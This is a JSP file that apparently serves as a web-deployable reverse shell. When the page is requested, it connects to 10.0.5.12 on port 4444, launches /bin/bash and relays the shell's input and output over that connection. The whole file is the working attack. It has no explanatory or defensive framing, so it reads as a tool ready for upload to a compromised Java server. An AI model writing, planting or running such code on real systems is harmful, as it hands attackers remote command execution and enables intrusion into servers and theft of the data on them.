<%@ page import="java.io.*,java.net.*" %>
<%!
public static void main(String[] args) {}
%>
<%
String ip = "10.0.5.12";
int port = 4444;

try {
    Socket s = new Socket(ip, port);
    Process p = Runtime.getRuntime().exec("/bin/bash");
    
    new Thread(() -> {
        try {
            InputStream pi = p.getInputStream();
            OutputStream so = s.getOutputStream();
            byte[] buffer = new byte[1024];
            int bytes;
            while ((bytes = pi.read(buffer)) != -1) {
                so.write(buffer, 0, bytes);
            }
        } catch (Exception e) {}
    }).start();
    
    new Thread(() -> {
        try {
            InputStream si = s.getInputStream();
            OutputStream po = p.getOutputStream();
            byte[] buffer = new byte[1024];
            int bytes;
            while ((bytes = si.read(buffer)) != -1) {
                po.write(buffer, 0, bytes);
            }
        } catch (Exception e) {}
    }).start();
    
    p.waitFor();
    s.close();
} catch (Exception e) {
    e.printStackTrace();
}
%>
